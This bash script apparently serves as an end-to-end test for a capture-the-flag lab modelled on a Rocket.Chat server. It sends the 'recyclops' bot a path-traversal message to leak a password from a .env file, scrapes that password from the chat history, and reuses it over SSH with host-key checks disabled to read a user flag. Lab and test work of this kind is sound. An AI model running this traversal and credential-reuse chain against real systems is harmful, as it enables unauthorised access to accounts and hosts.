#!/usr/bin/env bash
set -Eeuo pipefail
: "\${TARGET_IP:?TARGET_IP is required}"

CHAT='http://chat.office.paper'
USER_FLAG=$(jq -r '.flags.user' labs/paper/flags/releases/0.1.0.json)
login=$(curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
  -H 'Content-Type: application/json' -X POST \
  --data '{"user":"paperci","password":"PaperCi!2026"}' "$CHAT/api/v1/login")
uid=$(printf '%s' "$login" | jq -r '.data.userId')
token=$(printf '%s' "$login" | jq -r '.data.authToken')
test -n "$uid"
test -n "$token"

api() {
  curl --noproxy '*' -fsS --resolve "chat.office.paper:80:$TARGET_IP" \
    -H "X-User-Id: $uid" -H "X-Auth-Token: $token" \
    -H 'Content-Type: application/json' "$@"
}

dm=$(api -X POST "$CHAT/api/v1/im.open" --data '{"username":"recyclops"}')
room=$(printf '%s' "$dm" | jq -r '.room._id')
test -n "$room"

api -X POST "$CHAT/api/v1/chat.sendMessage" \
  --data "{\"message\":{\"rid\":\"$room\",\"msg\":\"file ../hubot/.env\"}}" >/dev/null

history=''
for attempt in $(seq 1 45); do
  history=$(api "$CHAT/api/v1/im.history?roomId=$room&count=50")
  if printf '%s' "$history" | jq -e '.messages[]? | select(.u.username == "recyclops" and (.msg | contains("ROCKETCHAT_PASSWORD=")))' >/dev/null; then
    break
  fi
  sleep 1
done

password=$(printf '%s' "$history" | jq -r '.messages[]? | select(.u.username == "recyclops") | .msg' \
  | sed -n 's/^export ROCKETCHAT_PASSWORD=//p' | head -n 1)
test -n "$password"

sshpass -p "$password" ssh -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no "dwight@$TARGET_IP" 'cat /home/dwight/user.txt' \
  > /tmp/paper-user-flag.txt
grep -Fq "$USER_FLAG" /tmp/paper-user-flag.txt
printf '%s' "$password" > "\${RUNNER_TEMP:-/tmp}/paper-dwight-password"
chmod 0600 "\${RUNNER_TEMP:-/tmp}/paper-dwight-password"
echo '[e2e] Recyclops credential disclosure and SSH User Flag passed'
